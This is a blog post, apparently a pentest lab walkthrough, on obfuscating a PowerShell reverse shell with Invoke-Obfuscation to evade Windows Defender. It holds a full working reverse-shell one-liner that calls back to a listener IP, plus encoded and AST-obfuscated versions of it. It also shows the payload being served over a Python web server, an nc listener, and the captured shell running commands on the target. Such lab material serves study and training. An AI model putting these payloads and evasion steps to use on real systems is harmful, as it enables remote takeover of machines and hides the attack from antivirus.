---
layout: post
title: "Obfuscating PowerShell Code"
date: "2026-12-28"
author: "r3kind1e"
header-img: "img/post-bg-Penetration Testing Student.png"
catalog:    true
tags: 
    - Penetration Testing Professional
    - Resource Development & Initial Access
    - PowerShell for Pentesters
---

# Obfuscating PowerShell Code
[Invoke-Obfuscation](https://github.com/danielbohannon/Invoke-Obfuscation)

[Reverse Shell Cheatsheet](https://github.com/swisskyrepo/PayloadsAllTheThings/blob/master/Methodology%20and%20Resources/Reverse%20Shell%20Cheatsheet.md)

Save the following powershell reverse shell as `shell.ps1` in `/root/Desktop/AVBypass/` directory.

```powershell
powershell -nop -c "$client = New-Object System.Net.Sockets.TCPClient('192.168.202.128',1234);$stream = $client.GetStream();[byte[]]$bytes = 0..65535|%{0};while(($i = $stream.Read($bytes, 0, $bytes.Length)) -ne 0){;$data = (New-Object -TypeName System.Text.ASCIIEncoding).GetString($bytes,0, $i);$sendback = (iex $data 2>&1 | Out-String );$sendback2 = $sendback + 'PS ' + (pwd).Path + '> ';$sendbyte = ([text.encoding]::ASCII).GetBytes($sendback2);$stream.Write($sendbyte,0,$sendbyte.Length);$stream.Flush()};$client.Close()"
```

```
┌──(root㉿kali)-[~/Desktop/AVBypass/Invoke-Obfuscation]
└─# apt install powershell
```

```
┌──(root㉿kali)-[~/Desktop/AVBypass/Invoke-Obfuscation]
└─# pwsh                 
PowerShell 7.6.10
```

```
┌──(root㉿kali)-[/root/Desktop/AVBypass/Invoke-Obfuscation]
└─PS> dir

    Directory: /root/Desktop/AVBypass/Invoke-Obfuscation

UnixMode         User Group         LastWriteTime         Size Name
--------         ---- -----         -------------         ---- ----
-rw-r--r--       root root       12/28/2026 04:49       131795 Invoke-Obfuscation.ps1
-rw-r--r--       root root       12/28/2026 04:49         2260 Invoke-Obfuscation.psd1
-rw-r--r--       root root       12/28/2026 04:49         4815 Invoke-Obfuscation.psm1
-rw-r--r--       root root       12/28/2026 04:49        11350 LICENSE
-rw-r--r--       root root       12/28/2026 04:49        40532 Out-CompressedCommand.ps1
-rw-r--r--       root root       12/28/2026 04:49        46942 Out-EncodedAsciiCommand.ps1
-rw-r--r--       root root       12/28/2026 04:49        51028 Out-EncodedBinaryCommand.ps1
-rw-r--r--       root root       12/28/2026 04:49        49484 Out-EncodedBXORCommand.ps1
-rw-r--r--       root root       12/28/2026 04:49        49340 Out-EncodedHexCommand.ps1
-rw-r--r--       root root       12/28/2026 04:49        48866 Out-EncodedOctalCommand.ps1
-rw-r--r--       root root       12/28/2026 04:49        51672 Out-EncodedSpecialCharOnlyCommand.ps1
-rw-r--r--       root root       12/28/2026 04:49        62620 Out-EncodedWhitespaceCommand.ps1
-rw-r--r--       root root       12/28/2026 04:49       258616 Out-ObfuscatedAst.ps1
-rw-r--r--       root root       12/28/2026 04:49       100300 Out-ObfuscatedStringCommand.ps1
-rw-r--r--       root root       12/28/2026 04:49       213452 Out-ObfuscatedTokenCommand.ps1
-rw-r--r--       root root       12/28/2026 04:49       195774 Out-PowerShellLauncher.ps1
-rw-r--r--       root root       12/28/2026 04:49        50590 Out-SecureStringCommand.ps1
-rw-r--r--       root root       12/28/2026 04:49         8326 README.md
```

```
┌──(root㉿kali)-[/root/Desktop/AVBypass/Invoke-Obfuscation]
└─PS> Import-Module ./Invoke-Obfuscation.psd1                                                                                                                                                                                              

┌──(root㉿kali)-[/root/Desktop/AVBypass/Invoke-Obfuscation]
└─PS> cd ..
```

```
┌──(root㉿kali)-[/root/Desktop/AVBypass]
└─PS> Invoke-Obfuscation
```

```
HELP MENU :: Available options shown below:                                                                                                                                                                                                

[*]  Tutorial of how to use this tool             TUTORIAL
[*]  Show this Help Menu                          HELP,GET-HELP,?,-?,/?,MENU
[*]  Show options for payload to obfuscate        SHOW OPTIONS,SHOW,OPTIONS
[*]  Clear screen                                 CLEAR,CLEAR-HOST,CLS
[*]  Execute ObfuscatedCommand locally            EXEC,EXECUTE,TEST,RUN
[*]  Copy ObfuscatedCommand to clipboard          COPY,CLIP,CLIPBOARD
[*]  Write ObfuscatedCommand Out to disk          OUT
[*]  Reset ALL obfuscation for ObfuscatedCommand  RESET
[*]  Undo LAST obfuscation for ObfuscatedCommand  UNDO
[*]  Go Back to previous obfuscation menu         BACK,CD ..
[*]  Quit Invoke-Obfuscation                      QUIT,EXIT
[*]  Return to Home Menu                          HOME,MAIN


Choose one of the below options:

[*] TOKEN       Obfuscate PowerShell command Tokens
[*] AST         Obfuscate PowerShell Ast nodes (PS3.0+)
[*] STRING      Obfuscate entire command as a String
[*] ENCODING    Obfuscate entire command via Encoding
[*] COMPRESS    Convert entire command to one-liner and Compress
[*] LAUNCHER    Obfuscate command args w/Launcher techniques (run once at end)


Invoke-Obfuscation> SET SCRIPTPATH /root/Desktop/AVBypass/shell.ps1

                                                                                                                                                                                                                                           
Successfully set ScriptPath:                                                                                                                                                                                                               
/root/Desktop/AVBypass/shell.ps1                                                                                                                                                                                                           
                                                                                                                                                                                                                                           

Choose one of the below options:

[*] TOKEN       Obfuscate PowerShell command Tokens
[*] AST         Obfuscate PowerShell Ast nodes (PS3.0+)
[*] STRING      Obfuscate entire command as a String
[*] ENCODING    Obfuscate entire command via Encoding
[*] COMPRESS    Convert entire command to one-liner and Compress
[*] LAUNCHER    Obfuscate command args w/Launcher techniques (run once at end)


Invoke-Obfuscation> ENCODING


Choose one of the below Encoding options to APPLY to current payload:

[*] ENCODING\1          Encode entire command as ASCII
[*] ENCODING\2          Encode entire command as Hex
[*] ENCODING\3          Encode entire command as Octal
[*] ENCODING\4          Encode entire command as Binary
[*] ENCODING\5          Encrypt entire command as SecureString (AES)
[*] ENCODING\6          Encode entire command as BXOR
[*] ENCODING\7          Encode entire command as Special Characters
[*] ENCODING\8          Encode entire command as Whitespace


Invoke-Obfuscation\Encoding> ASCII

                                                                                                                                                                                                                                           
ERROR: You entered an invalid option. Enter HELP for more information.                                                                                                                                                                     
       Valid options for current menu include: 1, 2, 3, 4, 5, 6, 7, 8


Choose one of the below Encoding options to APPLY to current payload:

[*] ENCODING\1          Encode entire command as ASCII
[*] ENCODING\2          Encode entire command as Hex
[*] ENCODING\3          Encode entire command as Octal
[*] ENCODING\4          Encode entire command as Binary
[*] ENCODING\5          Encrypt entire command as SecureString (AES)
[*] ENCODING\6          Encode entire command as BXOR
[*] ENCODING\7          Encode entire command as Special Characters
[*] ENCODING\8          Encode entire command as Whitespace


Invoke-Obfuscation\Encoding> 1

Executed:
  CLI:  Encoding\1
  FULL: Out-EncodedAsciiCommand -ScriptBlock $ScriptBlock -PassThru                                                                                                                                                                        
                                                                                                                                                                                                                                           
Result:
 "$(SEt 'ofS' '' )"+ [STrING]('36R99d108R105s101c110_116o32_61m32d78,101d119,45d79x98s106R101R99s116s32s83x121d115R116>101d109_46_78x101d116R46,83x111x99d107s101,116_115,46R84c67s80s67>108m105d101s110o116_40o39x49R57>50c46x49d54R56>46o50c48d50s46s49d50m56x39>44x49d50d51R52o41_59x36R115_116o114R101_97>109_32R61,32,36o99c108c105_101x110R116,46R71d101o116>83>116s114m101_97R109x40,41d59_91m98o121c116_101c91x93>93c36x98d121R116x101_115R32o61x32,48c46x46s54m53o53_51c53>124m37m123x48_125R59c119d104c105m108>101o40o40x36d105R32x61_32R36x115,116,114,101o97d109,46o82>101R97s100_40o36x98s121R116>101,115x44c32o48,44x32c36x98>121s116c101s115c46m76c101>110,103,116c104m41_41m32_45R110d101R32x48s41c123x59c36>100m97m116o97>32s61d32s40,78,101x119o45s79d98d106m101,99c116,32m45,84>121c112c101s78o97R109,101c32s83x121d115R116d101_109x46d84m101,120s116d46>65_83>67c73s73m69c110_99x111x100s105m110m103c41c46o71o101_116>83o116m114d105x110_103>40c36R98_121x116x101c115c44_48R44s32s36>105>41c59>36d115d101o110m100o98,97,99R107m32>61m32_40d105d101_120>32m36d100m97x116_97_32x50s62o38s49d32x124m32,79d117o116>45>83,116>114s105s110x103>32m41d59>36s115d101,110d100x98o97>99R107R50s32_61s32d36o115c101x110,100,98,97R99d107x32s43o32m39m80x83,32o39R32c43d32R40o112_119R100o41d46s80_97x116R104>32_43m32>39R62x32>39x59o36m115_101d110c100d98R121m116d101s32o61s32s40_91c116R101>120_116d46R101s110c99>111_100R105c110d103o93x58d58s65d83o67o73,73>41R46s71s101_116c66s121m116m101R115o40s36>115s101c110_100>98,97,99>107_50>41x59o36_115_116s114_101>97m109_46s87,114d105,116d101_40>36>115x101x110R100,98R121>116m101x44R48,44c36c115_101c110,100d98d121s116x101m46s76o101s110x103R116_104o41x59x36_115m116c114x101m97>109c46c70o108>117_115d104_40>41_125,59R36o99c108c105o101o110x116c46_67o108c111d115o101R40_41m10'.SPLit('d_xom,>cRs')| foREACh-objecT{([ChAr] [iNT]$_)} ) +"$( sEt-ItEm 'varIable:ofS'  ' ') "|&( $env:comSPEc[4,15,25]-JOin'')                                                                                                                                                                                                                      
                                                                                                                                                                                                                                           

Choose one of the below Encoding options to APPLY to current payload:

[*] ENCODING\1          Encode entire command as ASCII
[*] ENCODING\2          Encode entire command as Hex
[*] ENCODING\3          Encode entire command as Octal
[*] ENCODING\4          Encode entire command as Binary
[*] ENCODING\5          Encrypt entire command as SecureString (AES)
[*] ENCODING\6          Encode entire command as BXOR
[*] ENCODING\7          Encode entire command as Special Characters
[*] ENCODING\8          Encode entire command as Whitespace


Invoke-Obfuscation\Encoding> SET SCRIPTPATH /root/Desktop/AVBypass/shell.ps1

                                                                                                                                                                                                                                           
Successfully set ScriptPath:                                                                                                                                                                                                               
/root/Desktop/AVBypass/shell.ps1                                                                                                                                                                                                           
                                                                                                                                                                                                                                           

Choose one of the below Encoding options to APPLY to current payload:

[*] ENCODING\1          Encode entire command as ASCII
[*] ENCODING\2          Encode entire command as Hex
[*] ENCODING\3          Encode entire command as Octal
[*] ENCODING\4          Encode entire command as Binary
[*] ENCODING\5          Encrypt entire command as SecureString (AES)
[*] ENCODING\6          Encode entire command as BXOR
[*] ENCODING\7          Encode entire command as Special Characters
[*] ENCODING\8          Encode entire command as Whitespace


Invoke-Obfuscation\Encoding> RESET

                                                                                                                                                                                                                                           
WARNING: No obfuscation has been applied to ObfuscatedCommand. There is nothing to reset.                                                                                                                                                  


Choose one of the below Encoding options to APPLY to current payload:

[*] ENCODING\1          Encode entire command as ASCII
[*] ENCODING\2          Encode entire command as Hex
[*] ENCODING\3          Encode entire command as Octal
[*] ENCODING\4          Encode entire command as Binary
[*] ENCODING\5          Encrypt entire command as SecureString (AES)
[*] ENCODING\6          Encode entire command as BXOR
[*] ENCODING\7          Encode entire command as Special Characters
[*] ENCODING\8          Encode entire command as Whitespace


Invoke-Obfuscation\Encoding> BACK


Choose one of the below options:

[*] TOKEN       Obfuscate PowerShell command Tokens
[*] AST         Obfuscate PowerShell Ast nodes (PS3.0+)
[*] STRING      Obfuscate entire command as a String
[*] ENCODING    Obfuscate entire command via Encoding
[*] COMPRESS    Convert entire command to one-liner and Compress
[*] LAUNCHER    Obfuscate command args w/Launcher techniques (run once at end)


Invoke-Obfuscation> AST


Choose one of the below AST options:

[*] AST\NamedAttributeArgumentAst       Obfuscate NamedAttributeArgumentAst nodes
[*] AST\ParamBlockAst                   Obfuscate ParamBlockAst nodes
[*] AST\ScriptBlockAst                  Obfuscate ScriptBlockAst nodes
[*] AST\AttributeAst                    Obfuscate AttributeAst nodes
[*] AST\BinaryExpressionAst             Obfuscate BinaryExpressionAst nodes
[*] AST\HashtableAst                    Obfuscate HashtableAst nodes
[*] AST\CommandAst                      Obfuscate CommandAst nodes
[*] AST\AssignmentStatementAst          Obfuscate AssignmentStatementAst nodes
[*] AST\TypeExpressionAst               Obfuscate TypeExpressionAst nodes
[*] AST\TypeConstraintAst               Obfuscate TypeConstraintAst nodes
[*] AST\ALL                             Select All choices from above


Invoke-Obfuscation\AST> ALL


Choose one of the below AST\All options to APPLY to current payload:

[*] AST\ALL\1           Execute ALL Ast obfuscation techniques


Invoke-Obfuscation\AST\All> 1

Executed:
  CLI:  AST\All\1
  FULL: Out-ObfuscatedAst -ScriptBlock $ScriptBlock                                                                                                                                                                                        
                                                                                                                                                                                                                                           
Result:
Set-Variable -Name client -Value (New-Object System.Net.Sockets.TCPClient('192.168.202.128',1234));Set-Variable -Name stream -Value ($client.GetStream());[byte[]]$bytes = 0..65535|%{0};while((Set-Variable -Name i -Value ($stream.Read($bytes, 0, $bytes.Length))) -ne 0){;Set-Variable -Name data -Value ((New-Object -TypeName System.Text.ASCIIEncoding).GetString($bytes,0, $i));Set-Variable -Name sendback -Value (iex $data 2>&1 | Out-String );Set-Variable -Name sendback2 -Value ($sendback + 'PS ' + (pwd).Path + '> ');Set-Variable -Name sendbyte -Value (([text.encoding]::ASCII).GetBytes($sendback2));$stream.Write($sendbyte,0,$sendbyte.Length);$stream.Flush()};$client.Close()                            
                                                                                                                                                                                                                                           
                                                                                                                                                                                                                                           

Choose one of the below AST\All options to APPLY to current payload:

[*] AST\ALL\1           Execute ALL Ast obfuscation techniques
```

Save the above AST obfuscated powershell reverse shell as `obfuscated.ps1` in `/root/Desktop/AVBypass/` directory.

```
┌──(root㉿kali)-[~]
└─# cd /root/Desktop/AVBypass               
                                                                                                                    
┌──(root㉿kali)-[~/Desktop/AVBypass]
└─# ls
Invoke-Obfuscation  obfuscated.ps1  shell.ps1  vncviewer.exe
                                                                                                                    
┌──(root㉿kali)-[~/Desktop/AVBypass]
└─# python -m http.server
Serving HTTP on 0.0.0.0 port 8000 (http://0.0.0.0:8000/) ...
```

```
┌──(root㉿kali)-[~]
└─# nc -nvlp 1234
listening on [any] 1234 ...
```

On the Windows 10 target machine, only turn on the `Real-time protection`, and turn off the `Cloud-delivered protection` and `Automatic sample submission`.

![virus_and_threat_protection_settings.png](/img/in-post/tryhackme/virus_and_threat_protection_settings.png)

Download the `obfuscated.ps1` in Windows 10 browser from Kali Web Server, right click on it and `Run with PowerShell`.

```
┌──(root㉿kali)-[~/Desktop/AVBypass]
└─# python -m http.server
Serving HTTP on 0.0.0.0 port 8000 (http://0.0.0.0:8000/) ...
192.168.202.129 - - [28/Dec/2026 05:16:43] "GET / HTTP/1.1" 200 -
192.168.202.129 - - [28/Dec/2026 05:16:43] code 404, message File not found
192.168.202.129 - - [28/Dec/2026 05:16:43] "GET /favicon.ico HTTP/1.1" 404 -
192.168.202.129 - - [28/Dec/2026 05:16:52] "GET /obfuscated.ps1 HTTP/1.1" 200 -
```

We get a reverse shell on Kali Linux.

```
┌──(root㉿kali)-[~]
└─# nc -nvlp 1234
listening on [any] 1234 ...
connect to [192.168.202.128] from (UNKNOWN) [192.168.202.129] 50165

PS C:\Users\Undertaker\Downloads> whoami
desktop-upkihaq\undertaker
PS C:\Users\Undertaker\Downloads> systeminfo

Host Name:                 DESKTOP-UPKIHAQ
OS Name:                   Microsoft Windows 10 Pro
OS Version:                10.0.19045 N/A Build 19045
OS Manufacturer:           Microsoft Corporation
OS Configuration:          Standalone Workstation
OS Build Type:             Multiprocessor Free
Registered Owner:          Undertaker
```